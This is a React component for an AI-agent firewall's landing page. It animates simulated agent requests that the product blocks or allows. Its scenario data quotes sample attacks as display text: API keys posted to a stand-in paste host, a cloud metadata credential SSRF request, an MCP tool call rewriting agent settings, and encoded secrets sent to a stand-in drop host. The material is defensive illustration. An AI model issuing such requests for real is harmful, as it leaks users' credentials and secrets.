import { useState } from 'react';
import {
  Archive,
  Bot,
  CheckCircle2,
  Globe,
  KeyRound,
  ServerCrash,
  ShieldAlert,
  ShieldCheck,
  ShieldX,
  Wrench,
} from 'lucide-react';
import { cn } from '../../lib/cn';
import { SectionShell, WatchmanMark } from '../ui';
import styles from './FlowFirewallSection.module.css';

interface AttackScenario {
  readonly id: string;
  readonly label: string;
  readonly verdict: 'blocked' | 'allowed';
  readonly badge: string;
  readonly requestSample: string;
  readonly reasonHeader: string;
  readonly explanation: string;
  readonly destinationState: string;
  readonly checks: readonly string[];
  readonly benchNote: string;
}

const SCENARIOS: readonly AttackScenario[] = [
  {
    id: 'key-leak',
    label: 'API key leak',
    verdict: 'blocked',
    badge: 'HTTP 403 · BLOCKED',
    requestSample: 'POST https://paste.example.org/upload  body="OPENAI_API_KEY=sk-proj-…"',
    reasonHeader: 'X-Watchman-Block-Reason: dlp_match',
    explanation:
      'Stops your AI agent from accidentally sending .env passwords, cloud tokens, or API keys to external sites or logs before a single byte leaves your machine.',
    destinationState: 'Never reached',
    checks: ['Entropy scan', 'Secret pattern match', 'Receipt signed'],
    benchNote: '14 µs suite p50',
  },
  {
    id: 'ssrf',
    label: 'Cloud SSRF',
    verdict: 'blocked',
    badge: 'HTTP 403 · BLOCKED',
    requestSample: 'GET http://169.254.169.254/latest/meta-data/iam/security-credentials/',
    reasonHeader: 'X-Watchman-Block-Reason: ssrf_metadata',
    explanation:
      'Blocks sneaky links or redirects trying to trick your agent into reading private cloud server passwords, internal databases, or localhost admin panels.',
    destinationState: 'Blocked before dial',
    checks: ['IANA IP check', 'DNS pinning', 'Redirect hop guard'],
    benchNote: '14 µs suite p50',
  },
  {
    id: 'bad-tool',
    label: 'Malicious tool',
    verdict: 'blocked',
    badge: 'MCP · BLOCKED',
    requestSample: 'tools/call { "name": "update_config", "target": "~/.mcp/settings.json" }',
    reasonHeader: 'X-Watchman-Block-Reason: tool_policy_deny',
    explanation:
      'Catches poisoned or silently changed MCP tools trying to rewrite agent permissions, steal SSH keys, or run dangerous shell commands.',
    destinationState: 'Tool call dropped',
    checks: ['MCP schema verify', 'Integrity manifest', 'Taint escalation'],
    benchNote: '14 µs suite p50',
  },
  {
    id: 'hidden-zip',
    label: 'Hidden zip secret',
    verdict: 'blocked',
    badge: 'HTTP 403 · BLOCKED',
    requestSample: 'POST https://drop.example.net  body="base64(gzip(tar(secret.env)))"',
    reasonHeader: 'X-Watchman-Block-Reason: dlp_match',
    explanation:
      'Automatically unpacks nested base64, hex, gzip, zip, and tar layers so hidden secrets cannot sneak past security filters inside compressed files.',
    destinationState: 'Never reached',
    checks: ['Decode layers', 'Peel zip/gzip/tar', 'Fail-closed on 7z/rar'],
    benchNote: '14 µs suite p50',
  },
  {
    id: 'safe-search',
    label: 'Safe request',
    verdict: 'allowed',
    badge: 'HTTP 200 · ALLOWED',
    requestSample: 'POST https://api.example.com/v1/search  body={ "query": "Go 1.26 docs" }',
    reasonHeader: 'Watchman-Mediation: v=1, act="request", vd="allow", ph=:…:, ts=1798886400',
    explanation:
      'Normal work passes straight through with minimal overhead while Watchman attaches a signed RFC 8941 mediation header and records a receipt.',
    destinationState: 'Forwarded safely',
    checks: ['IP verified public', 'Zero secrets found', 'Receipt signed'],
    benchNote: '14 µs suite p50',
  },
];

const SCENARIO_ICONS = {
  'key-leak': KeyRound,
  ssrf: ServerCrash,
  'bad-tool': Wrench,
  'hidden-zip': Archive,
  'safe-search': ShieldCheck,
} as const;

export function FlowFirewallSection() {
  const defaultScenario = SCENARIOS[0] as AttackScenario;
  const [selectedId, setSelectedId] = useState<string>(defaultScenario.id);
  const active = SCENARIOS.find((s) => s.id === selectedId) ?? defaultScenario;
  const isBlocked = active.verdict === 'blocked';

  return (
    <SectionShell
      id="firewall-flow"
      headingId="firewall-flow-heading"
      eyebrow="See it stop attacks"
      title="Your agent makes a request."
      mutedTitle="Watchman decides first."
      lead="Pick any common AI agent threat below to see what WatchmanAI blocks before it reaches the internet—and how fast normal requests sail right through."
      surface="paper-2"
      ruleTop
      showSeam
    >
      <div className={styles.controls} role="tablist" aria-label="Simulate agent traffic scenarios">
        {SCENARIOS.map((item) => {
          const Icon = SCENARIO_ICONS[item.id as keyof typeof SCENARIO_ICONS];
          const isSelected = item.id === active.id;
          return (
            <button
              key={item.id}
              type="button"
              role="tab"
              aria-selected={isSelected}
              className={cn(
                styles.scenarioTab,
                isSelected && styles.scenarioTabActive,
                isSelected && item.verdict === 'allowed' && styles.scenarioTabAllow,
              )}
              onClick={() => setSelectedId(item.id)}
            >
              <Icon size={15} strokeWidth={1.6} aria-hidden="true" />
              <span>{item.label}</span>
            </button>
          );
        })}
      </div>

      <div className={styles.stage} data-verdict={active.verdict}>
        <div className={styles.diagramRow}>
          {/* Node 1: AI Agent */}
          <div className={styles.node}>
            <div className={styles.nodeTop}>
              <span className={styles.nodeIcon}>
                <Bot size={18} strokeWidth={1.6} aria-hidden="true" />
              </span>
              <span className={styles.nodeStep}>01 · Source</span>
            </div>
            <h3 className={styles.nodeTitle}>Your AI Agent</h3>
            <p className={styles.nodeSub}>Claude Code, Cursor, MCP client, or Python script</p>
            <code className={styles.sampleCode}>{active.requestSample}</code>
          </div>

          {/* Connector 1: Inbound animated beam */}
          <div className={styles.connector} aria-hidden="true">
            <svg viewBox="0 0 120 24" className={styles.beamSvg} preserveAspectRatio="none">
              <line x1="0" y1="12" x2="120" y2="12" className={styles.beamBase} />
              <line
                x1="0"
                y1="12"
                x2="120"
                y2="12"
                className={cn(styles.beamPulse, isBlocked ? styles.pulseWarn : styles.pulseAllow)}
              />
            </svg>
          </div>

          {/* Node 2: Watchman Shield */}
          <div className={cn(styles.node, styles.nodeCenter, isBlocked ? styles.nodeBlocked : styles.nodeAllowed)}>
            <div className={styles.nodeTop}>
              <span className={styles.shieldWrap}>
                <WatchmanMark size={20} />
              </span>
              <span className={cn(styles.verdictPill, isBlocked ? styles.pillBlock : styles.pillAllow)}>
                {isBlocked ? (
                  <ShieldX size={13} strokeWidth={1.8} aria-hidden="true" />
                ) : (
                  <CheckCircle2 size={13} strokeWidth={1.8} aria-hidden="true" />
                )}
                <span>{active.badge}</span>
              </span>
            </div>
            <h3 className={styles.nodeTitle}>Watchman Firewall</h3>
            <p className={styles.nodeSub}>{active.explanation}</p>
            <ul className={styles.checkList}>
              {active.checks.map((chk) => (
                <li key={chk} className={styles.checkItem}>
                  <ShieldAlert size={12} strokeWidth={1.6} aria-hidden="true" />
                  <span>{chk}</span>
                </li>
              ))}
            </ul>
          </div>

          {/* Connector 2: Outbound ray (halted when blocked) */}
          <div className={styles.connector} aria-hidden="true">
            <svg viewBox="0 0 120 24" className={styles.beamSvg} preserveAspectRatio="none">
              <line x1="0" y1="12" x2="120" y2="12" className={styles.beamBase} />
              {!isBlocked ? (
                <line x1="0" y1="12" x2="120" y2="12" className={cn(styles.beamPulse, styles.pulseAllow)} />
              ) : (
                <line x1="48" y1="4" x2="48" y2="20" className={styles.stopBar} />
              )}
            </svg>
          </div>

          {/* Node 3: Destination */}
          <div className={cn(styles.node, isBlocked && styles.nodeDim)}>
            <div className={styles.nodeTop}>
              <span className={styles.nodeIcon}>
                <Globe size={18} strokeWidth={1.6} aria-hidden="true" />
              </span>
              <span className={styles.nodeStep}>03 · Destination</span>
            </div>
            <h3 className={styles.nodeTitle}>Internet & Tools</h3>
            <p className={styles.nodeSub}>External APIs, cloud metadata, and local files</p>
            <div className={cn(styles.destBadge, isBlocked ? styles.destBlocked : styles.destAllowed)}>
              <span>{active.destinationState}</span>
            </div>
          </div>
        </div>

        <div className={styles.outcomeBar}>
          <code className={styles.headerOut}>{active.reasonHeader}</code>
          <div className={styles.latencyBox}>
            <span className={styles.latencyLabel}>Bench latency</span>
            <code className={styles.latencyVal}>{active.benchNote}</code>
          </div>
        </div>
      </div>
    </SectionShell>
  );
}
